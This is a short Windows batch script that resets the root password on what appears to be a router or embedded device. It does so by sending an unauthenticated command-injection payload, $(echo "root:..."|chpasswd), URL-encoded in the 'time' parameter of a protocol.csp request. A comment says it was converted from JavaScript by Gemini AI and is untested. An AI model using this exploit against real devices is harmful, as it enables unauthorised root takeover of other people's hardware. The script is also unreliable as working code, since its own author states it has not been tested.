@echo off
setlocal enabledelayedexpansion

:: js script converted using Gemini AI - dont know if this actually works, haven't tested
:: 1. Get the URL
set /p addr="Enter URL (default http://192.168.11.1): "
if "%addr%"=="" set addr=http://192.168.11.1

:: 2. Get the Password
set /p pass="Enter New Root Password: "

:: 3. Construct the Payload
:: We must manually escape the URL characters for the curl command.
:: Space = %20, " = %22, | = %7C, $ = %24, ( = %28, ) = %29
set "payload=%%24%%28echo%%20%%22root:%pass%%%22%%7Cchpasswd%%29"

:: 4. Execute the Request
echo Sending request to %addr%...

:: Using curl (built into Windows 10/11)
curl -s -w "%%{http_code}" -o nul "%addr%/protocol.csp?fname=system&opt=time_conf&time=%payload%&math=0.35888583795248097&function=set" > temp_res.txt

:: 5. Check Result
set /p response=<temp_res.txt
del temp_res.txt

if "%response%"=="200" (
    echo Password changed (HTTP 200)
) else (
    echo Failed with status: %response%
)

pause